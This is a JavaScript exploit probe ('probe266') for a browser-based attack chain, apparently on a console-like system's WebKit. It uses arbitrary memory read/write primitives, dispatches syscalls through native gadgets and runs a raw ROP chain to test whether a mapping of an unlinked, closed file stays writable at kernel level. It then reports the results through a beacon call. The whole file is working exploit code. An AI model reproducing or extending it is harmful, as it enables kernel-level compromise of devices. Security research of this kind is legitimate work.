// probe266 — PFS pager vs unlinked-inode lifetime.
// R0: open/create the file -> fd
// R1: ftruncate(fd, 0x2000); pwrite 0x42 at 0 and 0x1000
// R2: mmap(fd, 0x2000, RW, SHARED) -> addr; unlink(path); close(fd);
//     raw write 0x4141.. through the mapping (faults the pager on the
//     unlinked/closed inode); poc_finish reads it back.
const P266_PATH = '/user/system/webkit/webbrowser/p266_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P266_path = 0, P266_buf = 0, P266_stbuf = 0;
let P266_fd = -1, P266_mmap = -2, P266_unlink = -2, P266_close = -2;

function P266_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P266_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P266_path = P266_str(P266_PATH);
  P266_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P266_buf + i, 0x42);
  P266_stbuf = malloc(0x80);
  for (let i = 0; i < 0x80; i++) write8(P266_stbuf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P266_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P266_prev(1);
    P266_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P266_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P266_fd, P266_buf, 0x100, 0], tag: 'pw0' },
      { rax: 476, address: t.syscall_wrapper, args: [P266_fd, P266_buf, 0x100, 0x1000], tag: 'pw1' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P266_fd;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const mmapSlot = native_context.stage.backing + 0xc000 + 1 * 8;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x2000, 3, 1, fd, 0], tag: 'mmap' },
    { rax: 10, address: t.syscall_wrapper, args: [P266_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { raw: [
      t.pop_rdi, mmapSlot, MOV_EDI,
      t.pop_rax, 0x4141414141414141n,
      t.store_rax,
    ], tag: 'mapwrite' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  P266_mmap = g(1); P266_unlink = g(2); P266_close = g(3);
  let hex = '', rerr = '';
  const addr = P266_mmap;
  if (addr > 0) {
    try {
      const bytes = read_memory(addr, 0x20, 'P266_MAP');
      for (let i = 0; i < 0x20; i++) hex += ('0' + bytes[i].toString(16)).slice(-2);
    } catch (e) { rerr = String((e && e.message) || e).slice(0, 40); }
  }
  beacon('P266', `fd=${P266_fd}|mmap=0x${P266_mmap.toString(16)}|unlink=${P266_unlink}|close=${P266_close}|map=${hex}|rerr=${rerr}`);
}
